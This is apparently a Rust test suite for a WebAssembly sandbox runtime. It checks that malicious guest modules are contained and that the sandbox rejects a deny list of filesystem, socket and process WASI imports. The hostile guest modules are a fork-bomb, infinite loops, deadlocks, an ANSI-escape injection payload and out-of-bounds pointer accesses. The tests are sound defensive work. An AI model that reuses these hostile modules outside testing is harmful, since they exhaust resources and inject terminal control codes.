                let bomb_limits = fs::read_to_string(format!("/proc/{bomb_pid}/limits")).unwrap();
                assert_eq!(parse_limit(&bomb_limits, "Max processes"), Some((0, 0)));

                // Muestrear pico real de hilos y RSS durante todo el step_frame de la fork-bomb.
                let stop_sampler = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
                let stop_flag = std::sync::Arc::clone(&stop_sampler);
                let sampler = thread::spawn(move || {
                    let mut peak_threads = 0u32;
                    let mut peak_rss_kb = 0u64;
                    while !stop_flag.load(std::sync::atomic::Ordering::Acquire) {
                        if let Ok(st) = fs::read_to_string(format!("/proc/{bomb_pid}/status")) {
                            if let Some(t) =
                                status_field(&st, "Threads:").and_then(|v| v.parse::<u32>().ok())
                            {
                                peak_threads = peak_threads.max(t);
                            }
                            for key in ["VmRSS:", "VmHWM:"] {
                                if let Some(kb) = status_field(&st, key)
                                    .and_then(|v| v.split_whitespace().next())
                                    .and_then(|v| v.parse::<u64>().ok())
                                {
                                    peak_rss_kb = peak_rss_kb.max(kb);
                                }
                            }
                        }
                        thread::sleep(Duration::from_millis(1));
                    }
                    (peak_threads, peak_rss_kb)
                });

                let rep = mgr.step_frame(bomb_s, bomb_id, 16, 10, vec![]).unwrap();
                stop_sampler.store(true, std::sync::atomic::Ordering::Release);
                let (peak_threads, peak_rss_kb) = sampler.join().unwrap();
                assert_eq!(rep.logs, vec!["cap"]);
                assert!(
                    peak_threads <= 2 + 2,
                    "pico de hilos excedido durante fork-bomb: {peak_threads}"
                );
                assert!(
                    peak_rss_kb <= 512 * 1024,
                    "pico de RSS excesivo durante fork-bomb: {peak_rss_kb} KiB"
                );
                let bomb_status_after =
                    fs::read_to_string(format!("/proc/{bomb_pid}/status")).unwrap();
                assert!(thread_count_from_status(&bomb_status_after) <= 2 + 2);
                mgr.destroy(bomb_s, bomb_id).unwrap();
                wait_no_pid(bomb_pid);

                // Pestaña sana vecina sigue intacta y con latencia acotada.
                let t0 = Instant::now();
                assert!(mgr.step_frame(safe_s, safe_id, 16, 20, vec![]).is_ok());
                let safe_latency = t0.elapsed();
                assert!(
                    safe_latency < Duration::from_millis(500),
                    "latencia excesiva en pestaña vecina tras fork-bomb: {safe_latency:?}"
                );

                // 3) Bucle infinito en worker cortado por epoch_interruption (join devuelve -2).
                let spin_s = SessionId(703);
                let spin_id = mgr
                    .spawn(spin_s, &worker_infinite_loop_wasm(), 4, 4)
                    .unwrap();
                let spin_pid = mgr.child_pid(spin_s, spin_id).unwrap();
                let spin_rep = mgr.step_frame(spin_s, spin_id, 16, 30, vec![]).unwrap();
                assert_eq!(spin_rep.logs, vec!["wto"]);
                mgr.destroy(spin_s, spin_id).unwrap();
                wait_no_pid(spin_pid);
                assert!(mgr.step_frame(safe_s, safe_id, 16, 40, vec![]).is_ok());

                // 4) Deadlock en worker (memory.atomic.wait32 infinito): hijo termina limpio sin fugas.
                let dl_s = SessionId(704);
                let dl_id = mgr.spawn(dl_s, &worker_deadlock_wasm(), 4, 4).unwrap();
                let dl_pid = mgr.child_pid(dl_s, dl_id).unwrap();
                let dl_err = mgr.step_frame(dl_s, dl_id, 16, 50, vec![]).unwrap_err();
                assert!(
                    matches!(dl_err, AbiError::Timeout | AbiError::ExecutionFailed),
                    "esperaba Timeout/ExecutionFailed en deadlock worker, obtuvo {dl_err:?}"
                );
                let _ = mgr.destroy(dl_s, dl_id);
                wait_no_pid(dl_pid);
                assert!(mgr.step_frame(safe_s, safe_id, 16, 60, vec![]).is_ok());

                // 5) Deadlock en hilo principal: watchdog del padre mata el hijo y recupera cuota.
                let mdl_s = SessionId(705);
                let mdl_id = mgr.spawn(mdl_s, &main_deadlock_wasm(), 4, 4).unwrap();
                let mdl_pid = mgr.child_pid(mdl_s, mdl_id).unwrap();
                assert_eq!(
                    mgr.step_frame(mdl_s, mdl_id, 16, 70, vec![]),
                    Err(AbiError::ExecutionFailed)
                );
                wait_no_pid(mdl_pid);
                assert!(mgr.step_frame(safe_s, safe_id, 16, 80, vec![]).is_ok());

                // 6) SIGKILL en caliente sobre hijo multihilo.
                let kill_s = SessionId(706);
                let kill_id = mgr.spawn(kill_s, &fork_bomb_wasm(), 4, 4).unwrap();
                let kill_pid = mgr.child_pid(kill_s, kill_id).unwrap();
                assert!(
                    Command::new("kill")
                        .args(["-KILL", &kill_pid.to_string()])
                        .status()
                        .unwrap()
                        .success()
                );
                assert_eq!(
                    mgr.step_frame(kill_s, kill_id, 16, 90, vec![]),
                    Err(AbiError::ExecutionFailed)
                );
                wait_no_pid(kill_pid);
                assert!(mgr.step_frame(safe_s, safe_id, 16, 100, vec![]).is_ok());

                // 7) Recuperación de cuotas: una nueva sesión multihilo vuelve a ejecutarse bien
                //    y no quedan hilos ni procesos residuales en el padre ni hijos.
                let rec_s = SessionId(707);
                let rec_id = mgr.spawn(rec_s, &parallel_barrier_wasm(), 4, 2).unwrap();
                let rec_pid = mgr.child_pid(rec_s, rec_id).unwrap();
                let rec_rep = mgr.step_frame(rec_s, rec_id, 16, 110, vec![]).unwrap();
                assert!(rec_rep.presented.is_some());
                mgr.destroy(rec_s, rec_id).unwrap();
                wait_no_pid(rec_pid);

                mgr.clear_all();
                assert!(live_children().is_empty());
                let parent_threads_after =
                    thread_count_from_status(&fs::read_to_string("/proc/self/status").unwrap());
                assert!(
                    parent_threads_after <= parent_threads_before + 1,
                    "hilos residuales en padre: before={parent_threads_before}, after={parent_threads_after}"
                );
            },
        );
    }
}

mod wasi01_tests {
    use super::*;
    use wasos_protocol::{
        SessionId, WASI_ERRNO_BADF, WASI_ERRNO_FAULT, WASI_ERRNO_INVAL, WASI_ERRNO_SUCCESS,
    };
    use wasos_worker::ProcessAbiManager;

    fn wasi_lite_roundtrip_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "clock_time_get" (func $clock (param i32 i64 i32) (result i32)))
                (import "wasi_snapshot_preview1" "fd_write" (func $fd_write (param i32 i32 i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "random_get" (func $random_get (param i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "args_sizes_get" (func $args_sizes (param i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "args_get" (func $args_get (param i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "environ_sizes_get" (func $env_sizes (param i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "environ_get" (func $env_get (param i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "proc_exit" (func $proc_exit (param i32)))

                (memory (export "memory") 2)
                ;; 100..: strings for multi-iov stdout and stderr
                (data (i32.const 100) "hola-")
                (data (i32.const 110) "stdout\n")
                (data (i32.const 120) "aviso-stderr\n")
                ;; 200..216: 2 ciovecs for stdout
                (data (i32.const 200) "\64\00\00\00\05\00\00\00\6e\00\00\00\07\00\00\00")
                ;; 224..232: 1 ciovec for stderr
                (data (i32.const 224) "\78\00\00\00\0d\00\00\00")
                ;; 300: nwritten, 316: clock_rt, 324: clock_mono
                ;; 340: argc, 344: argv_buf, 348: envc, 352: env_buf
                ;; 400..432: rand1, 440..472: rand2
                ;; 500..: scratch for hex logging

                (func $log_u64 (param $v i64)
                    (local $pos i32)
                    (local $n i64)
                    (local.set $pos (i32.const 600))
                    (local.set $n (local.get $v))
                    (if (i64.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i64.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8
                                        (local.get $pos)
                                        (i32.add (i32.const 48) (i32.wrap_i64 (i64.rem_u (local.get $n) (i64.const 10))))
                                    )
                                    (local.set $n (i64.div_u (local.get $n) (i64.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 600) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    (local $rc i32)
                    (local $i i32)
                    (local $same i32)
                    (local $nz i32)

                    (if (i32.eq (local.get $dt) (i32.const 1))
                        (then
                            ;; 1) clock_time_get REALTIME (0) & MONOTONIC (1)
                            (local.set $rc (call $clock (i32.const 0) (i64.const 0) (i32.const 316)))
                            (call $log_u64 (i64.extend_i32_u (local.get $rc)))
                            (call $log_u64 (i64.load (i32.const 316)))
                            (local.set $rc (call $clock (i32.const 1) (i64.const 0) (i32.const 324)))
                            (call $log_u64 (i64.extend_i32_u (local.get $rc)))
                            (call $log_u64 (i64.load (i32.const 324)))

                            ;; 2) fd_write stdout (multi-iov) & stderr
                            (local.set $rc (call $fd_write (i32.const 1) (i32.const 200) (i32.const 2) (i32.const 300)))
                            (call $log_u64 (i64.extend_i32_u (local.get $rc)))
                            (call $log_u64 (i64.extend_i32_u (i32.load (i32.const 300))))
                            (local.set $rc (call $fd_write (i32.const 2) (i32.const 224) (i32.const 1) (i32.const 300)))
                            (call $log_u64 (i64.extend_i32_u (local.get $rc)))
                            (call $log_u64 (i64.extend_i32_u (i32.load (i32.const 300))))

                            ;; 3) args / environ siempre vacíos
                            (i32.store (i32.const 340) (i32.const 99))
                            (i32.store (i32.const 344) (i32.const 99))
                            (i32.store (i32.const 348) (i32.const 99))
                            (i32.store (i32.const 352) (i32.const 99))
                            (call $log_u64 (i64.extend_i32_u (call $args_sizes (i32.const 340) (i32.const 344))))
                            (call $log_u64 (i64.extend_i32_u (call $args_get (i32.const 700) (i32.const 704))))
                            (call $log_u64 (i64.extend_i32_u (call $env_sizes (i32.const 348) (i32.const 352))))
                            (call $log_u64 (i64.extend_i32_u (call $env_get (i32.const 708) (i32.const 712))))
                            (call $log_u64 (i64.extend_i32_u
                                (i32.or
                                    (i32.or (i32.load (i32.const 340)) (i32.load (i32.const 344)))
                                    (i32.or (i32.load (i32.const 348)) (i32.load (i32.const 352)))
                                )
                            ))
                        )
                    )

                    (if (i32.eq (local.get $dt) (i32.const 2))
                        (then
                            ;; 4) random_get: dos bloques de 32 bytes distintos y no nulos
                            (local.set $rc (call $random_get (i32.const 400) (i32.const 32)))
                            (call $log_u64 (i64.extend_i32_u (local.get $rc)))
                            (local.set $rc (call $random_get (i32.const 440) (i32.const 32)))
                            (call $log_u64 (i64.extend_i32_u (local.get $rc)))
                            (local.set $i (i32.const 0))
                            (local.set $same (i32.const 1))
                            (local.set $nz (i32.const 0))
                            (block $end
                                (loop $cmp
                                    (br_if $end (i32.ge_u (local.get $i) (i32.const 32)))
                                    (if (i32.ne (i32.load8_u (i32.add (i32.const 400) (local.get $i))) (i32.const 0))
                                        (then (local.set $nz (i32.const 1)))
                                    )
                                    (if (i32.ne
                                            (i32.load8_u (i32.add (i32.const 400) (local.get $i)))
                                            (i32.load8_u (i32.add (i32.const 440) (local.get $i)))
                                        )
                                        (then (local.set $same (i32.const 0)))
                                    )
                                    (local.set $i (i32.add (local.get $i) (i32.const 1)))
                                    (br $cmp)
                                )
                            )
                            (call $log_u64 (i64.extend_i32_u (local.get $nz)))
                            (call $log_u64 (i64.extend_i32_u (local.get $same)))
                        )
                    )

                    (if (i32.eq (local.get $dt) (i32.const 3))
                        (then
                            ;; 5) proc_exit controlado: nunca debe continuar al log siguiente
                            (call $proc_exit (i32.const 42))
                            (drop (call $log (i32.const 100) (i32.const 5)))
                        )
                    )
                )
            )"#,
        )
        .unwrap()
    }

    fn wasi_lite_runtime_attack_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "clock_time_get" (func $clock (param i32 i64 i32) (result i32)))
                (import "wasi_snapshot_preview1" "fd_write" (func $fd_write (param i32 i32 i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "random_get" (func $random_get (param i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "args_sizes_get" (func $args_sizes (param i32 i32) (result i32)))
                (import "wasi_snapshot_preview1" "environ_sizes_get" (func $env_sizes (param i32 i32) (result i32)))

                (memory (export "memory") 2)
                ;; ANSI escape attack payload
                (data (i32.const 100) "ok\1b[31m")
                ;; ciovec pointing to ANSI payload
                (data (i32.const 200) "\64\00\00\00\07\00\00\00")
                ;; ciovec pointing out of bounds (ptr=0x7fff0000, len=4)
                (data (i32.const 216) "\00\00\ff\7f\04\00\00\00")

                (func $log_u32 (param $v i32)
                    (local $pos i32)
                    (local $n i32)
                    (local.set $pos (i32.const 600))
                    (local.set $n (local.get $v))
                    (if (i32.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i32.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8
                                        (local.get $pos)
                                        (i32.add (i32.const 48) (i32.rem_u (local.get $n) (i32.const 10)))
                                    )
                                    (local.set $n (i32.div_u (local.get $n) (i32.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 600) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    ;; fd_write stdin (0) y fd arbitrario (3) -> BADF (8)
                    (call $log_u32 (call $fd_write (i32.const 0) (i32.const 200) (i32.const 1) (i32.const 300)))
                    (call $log_u32 (call $fd_write (i32.const 3) (i32.const 200) (i32.const 1) (i32.const 300)))
                    ;; ANSI escape -> INVAL (28)
                    (call $log_u32 (call $fd_write (i32.const 1) (i32.const 200) (i32.const 1) (i32.const 300)))
                    ;; iovs_len > 16 -> INVAL (28)
                    (call $log_u32 (call $fd_write (i32.const 1) (i32.const 200) (i32.const 17) (i32.const 300)))
                    ;; OOB ciovec -> FAULT (21)
                    (call $log_u32 (call $fd_write (i32.const 1) (i32.const 216) (i32.const 1) (i32.const 300)))
                    ;; random_get > 64 KiB -> INVAL (28), OOB -> FAULT (21)
                    (call $log_u32 (call $random_get (i32.const 400) (i32.const 65537)))
                    (call $log_u32 (call $random_get (i32.const 131070) (i32.const 8)))
                    ;; clock_time_get reloj inválido -> INVAL (28)
                    (call $log_u32 (call $clock (i32.const 2) (i64.const 0) (i32.const 320)))
                    ;; args_sizes_get / environ_sizes_get OOB -> FAULT (21)
                    (call $log_u32 (call $args_sizes (i32.const 131070) (i32.const 320)))
                    (call $log_u32 (call $env_sizes (i32.const 320) (i32.const 131070)))
                )
            )"#,
        )
        .unwrap()
    }

    #[test]
    fn abi_wasi_lite_roundtrip() {
        supervised("wasi01_tests::abi_wasi_lite_roundtrip", || {
            assert!(live_children().is_empty());
            let limits = AbiLimits::default().with_wasi_lite(true);
            let mut mgr = ProcessAbiManager::with_limits(
                env!("CARGO_BIN_EXE_wasos-app"),
                ["--abi-child"],
                limits,
            )
            .unwrap();

            let safe_s = SessionId(801);
            let safe_id = mgr.spawn(safe_s, &interactive_wasm(), 4, 4).unwrap();

            let wasi_s = SessionId(802);
            let wasi_id = mgr
                .spawn(wasi_s, &wasi_lite_roundtrip_wasm(), 4, 4)
                .unwrap();
            let wasi_pid = mgr.child_pid(wasi_s, wasi_id).unwrap();

            // Confirmar confinamiento Linux intacto (sin relajar seccomp ni capacidades).
            let parent_status = fs::read_to_string("/proc/self/status").unwrap();
            let parent_filters = seccomp_filter_count(&parent_status).unwrap();
            let status_text = fs::read_to_string(format!("/proc/{wasi_pid}/status")).unwrap();
            verify_seccomp_inheritance(parent_filters, &status_text).unwrap();
            assert_eq!(
                status_field(&status_text, "CapEff:"),
                Some("0000000000000000")
            );

            // Frame 1: reloj del host, fd_write multi-iov stdout/stderr y args/environ vacíos.
            let rep1 = mgr.step_frame(wasi_s, wasi_id, 1, 12_345, vec![]).unwrap();
            assert_eq!(
                rep1.logs,
                vec![
                    WASI_ERRNO_SUCCESS.to_string(),
                    "12345000000".to_string(),
                    WASI_ERRNO_SUCCESS.to_string(),
                    "12345000000".to_string(),
                    "hola-stdout".to_string(),
                    WASI_ERRNO_SUCCESS.to_string(),
                    "12".to_string(),
                    "aviso-stderr".to_string(),
                    WASI_ERRNO_SUCCESS.to_string(),
                    "13".to_string(),
                    WASI_ERRNO_SUCCESS.to_string(),
                    WASI_ERRNO_SUCCESS.to_string(),
                    WASI_ERRNO_SUCCESS.to_string(),
                    WASI_ERRNO_SUCCESS.to_string(),
                    "0".to_string(),
                ]
            );

            // Frame 2: random_get usa CSPRNG real acotado (no nulo y dos llamadas distintas).
            let rep2 = mgr.step_frame(wasi_s, wasi_id, 2, 12_361, vec![]).unwrap();
            assert_eq!(
                rep2.logs,
                vec![
                    WASI_ERRNO_SUCCESS.to_string(),
                    WASI_ERRNO_SUCCESS.to_string(),
                    "1".to_string(),
                    "0".to_string(),
                ]
            );

            // Frame 3: proc_exit(42) controlado sin matar el host ni pestañas vecinas.
            let exit_err = mgr
                .step_frame(wasi_s, wasi_id, 3, 12_377, vec![])
                .unwrap_err();
            assert_eq!(exit_err, AbiError::Exited(42));
            mgr.destroy(wasi_s, wasi_id).unwrap();
            wait_no_pid(wasi_pid);

            // La pestaña vecina sigue intacta.
            assert!(mgr.step_frame(safe_s, safe_id, 16, 12_393, vec![]).is_ok());

            mgr.clear_all();
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn abi_wasi_lite_ambient_escape_attack() {
        supervised("wasi01_tests::abi_wasi_lite_ambient_escape_attack", || {
            assert!(live_children().is_empty());

            // 1) Por defecto (wasi_lite == false), incluso el subconjunto inocuo sigue prohibido.
            let mut default_mgr = ProcessAbiManager::with_limits(
                env!("CARGO_BIN_EXE_wasos-app"),
                ["--abi-child"],
                AbiLimits::default(),
            )
            .unwrap();
            assert_eq!(
                default_mgr.spawn(SessionId(810), &wasi_lite_roundtrip_wasm(), 4, 4),
                Err(AbiError::ForbiddenImport)
            );
            default_mgr.clear_all();

            // 2) Con wasi_lite == true, imports ambientales de FS, red o firmas erróneas se rechazan.
            let limits = AbiLimits::default().with_wasi_lite(true);
            let mut mgr = ProcessAbiManager::with_limits(
                env!("CARGO_BIN_EXE_wasos-app"),
                ["--abi-child"],
                limits,
            )
            .unwrap();

            for (module, name, sig) in [
                (
                    "wasi_snapshot_preview1",
                    "path_open",
                    "(param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "path_create_directory",
                    "(param i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "path_unlink_file",
                    "(param i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "path_rename",
                    "(param i32 i32 i32 i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "path_filestat_get",
                    "(param i32 i32 i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "fd_read",
                    "(param i32 i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "fd_close",
                    "(param i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "fd_readdir",
                    "(param i32 i32 i32 i64 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "fd_prestat_get",
                    "(param i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "fd_prestat_dir_name",
                    "(param i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "sock_open",
                    "(param i32 i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "sock_accept",
                    "(param i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "sock_recv",
                    "(param i32 i32 i32 i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "sock_send",
                    "(param i32 i32 i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "poll_oneoff",
                    "(param i32 i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "proc_raise",
                    "(param i32) (result i32)",
                ),
                (
                    "wasi_unstable",
                    "fd_write",
                    "(param i32 i32 i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "fd_write",
                    "(param i32 i32) (result i32)",
                ),
                (
                    "wasi_snapshot_preview1",
                    "proc_exit",
                    "(param i32) (result i32)",
                ),
            ] {
                let wasm = wat::parse_str(format!(
                    r#"(module
                        (import "{module}" "{name}" (func $bad {sig}))
                        (memory (export "memory") 1)
                        (func (export "wasos_init") (param i32 i32))
                        (func (export "wasos_frame") (param i32))
                    )"#
                ))
                .unwrap();
                assert_eq!(
                    mgr.spawn(SessionId(811), &wasm, 4, 4),
                    Err(AbiError::ForbiddenImport),
                    "debe rechazar {module}::{name} {sig}"
                );
            }

            // 3) Ataques en tiempo de ejecución dentro de wasos-abi-child.
            let atk_s = SessionId(812);
            let atk_id = mgr
                .spawn(atk_s, &wasi_lite_runtime_attack_wasm(), 4, 4)
                .unwrap();
            let atk_pid = mgr.child_pid(atk_s, atk_id).unwrap();
            let rep = mgr.step_frame(atk_s, atk_id, 16, 500, vec![]).unwrap();
            assert_eq!(
                rep.logs,
                vec![
                    WASI_ERRNO_BADF.to_string(),
                    WASI_ERRNO_BADF.to_string(),
                    WASI_ERRNO_INVAL.to_string(),
                    WASI_ERRNO_INVAL.to_string(),
                    WASI_ERRNO_FAULT.to_string(),
                    WASI_ERRNO_INVAL.to_string(),
                    WASI_ERRNO_FAULT.to_string(),
                    WASI_ERRNO_INVAL.to_string(),
                    WASI_ERRNO_FAULT.to_string(),
                    WASI_ERRNO_FAULT.to_string(),
                ]
            );
            mgr.destroy(atk_s, atk_id).unwrap();
            wait_no_pid(atk_pid);

            // 4) proc_exit(0) durante wasos_init se contiene limpiamente sin procesos huérfanos.
            let init_exit_wasm = wat::parse_str(
                r#"(module
                    (import "wasi_snapshot_preview1" "proc_exit" (func $proc_exit (param i32)))
                    (memory (export "memory") 1)
                    (func (export "wasos_init") (param i32 i32)
                        (call $proc_exit (i32.const 0))
                    )
                    (func (export "wasos_frame") (param i32))
                )"#,
            )
            .unwrap();
            assert_eq!(
                mgr.spawn(SessionId(813), &init_exit_wasm, 4, 4),
                Err(AbiError::Exited(0))
            );

            mgr.clear_all();
            assert!(live_children().is_empty());
        });
    }
}
